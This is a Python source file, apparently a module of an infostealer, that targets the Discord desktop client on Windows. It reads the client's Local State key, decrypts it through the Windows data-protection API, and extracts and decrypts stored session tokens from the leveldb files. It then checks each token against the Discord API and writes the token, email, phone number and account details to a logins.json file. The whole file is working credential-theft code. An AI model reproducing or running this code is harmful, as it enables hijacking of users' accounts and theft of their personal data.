from utils import decrypt, ENCODING
import os, json, base64, win32crypt, re, shutil
from requests import get
from sqlite3 import connect
from pythoncom import CoInitialize


class Discord:
    def __init__(self, mainTempPath: str = "/") -> None:
        self.ROAMING = os.getenv("appdata")
        self.PATH = os.path.join(self.ROAMING, "discord", "Local Storage", "leveldb")
        self.folderPath = mainTempPath + "/Discord"
        try:
            shutil.rmtree(self.folderPath)
        except Exception as e:
            ...
        os.mkdir(self.folderPath)


    def start(self):
        CoInitialize()
        self.get_secret_key()
        if not self.secret_key: return False
        self.file = open(f'{self.folderPath}/logins.json', 'w', encoding="utf-8")
        self.result = []
        tokenss = self.getTokens()
        if not tokenss: return False
        count = 0
        for token in tokenss:
            if self.tokenWork(token): count += 1
        self.file.write(str(self.result))
        self.file.close()
        return count


    def get_secret_key(self):
        try:
            with open(self.PATH.replace(r"Local Storage\leveldb", "Local State"), "r", encoding='utf-8') as f:
                local_state = f.read()
                local_state = json.loads(local_state)
            secret_key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
            secret_key = secret_key[5:] 
            self.secret_key = win32crypt.CryptUnprotectData(secret_key, None, None, None, 0)[1]
        except:
            self.secret_key = False


    def getTokens(self):
        try:
            tkns = set()
            for p in os.listdir(self.PATH):
                full_path = os.path.join(self.PATH, p)
                if full_path[-3:] in ["log", "ldb"]:
                    with open(full_path, "r", encoding="utf-8", errors="ignore") as files:
                        for tokens in re.findall(r"dQw4w9WgXcQ:[^\"]*", files.read()):
                            if tokens:
                                enc_token = base64.b64decode(tokens.split("dQw4w9WgXcQ:")[1])
                                dec_token = decrypt(self.secret_key, enc_token)
                                tkns.add(dec_token.decode(ENCODING))
            return list(tkns)
        except:
            return False
    
    def tokenWork(self, token):
        try:
            header = {
                    'Authorization' : token
        }
            res = get("https://discord.com/api/v8/users/@me", headers=header)
            data =  res.json()
            username = data['username']
            avatar = data.get("avatar", False)
            premium_type = data.get("premium_type", None)
            id = data['id']
            name = data['global_name']
            email = data['email']
            phone = data['phone']
            if premium_type == 0:
                nitroType='None'
            elif premium_type == 1:
                nitroType = 'Nitro Classic'
            elif premium_type == 2:
                nitroType = 'Nitro'
            elif premium_type == 3:
                nitroType = 'Nitro Basic'
            else:
                nitroType = 'None'
            if avatar:
                with get(f"https://cdn.discordapp.com/avatars/{data['id']}/{avatar}.png", headers=header) as av:
                    if av.status_code == 200:
                        avLink = f"https://cdn.discordapp.com/avatars/{data['id']}/{avatar}.png"
                    else:
                        avLink = f"https://cdn.discordapp.com/avatars/{data['id']}/{avatar}.gif"
            else:
                avLink = "https://support.discord.com/hc/user_images/PRywUXcqg0v5DD6s7C3LyQ.jpeg"
            self.result.append({
                "token": token,
                "id": id,
                'username': username,
                'name': name,
                'email': email,
                'phone': phone,
                "avatar": avLink,
                'nitro': nitroType
            })
            return True
        except: return False



if __name__ == "__main__":
    ds = Discord("browsercheck")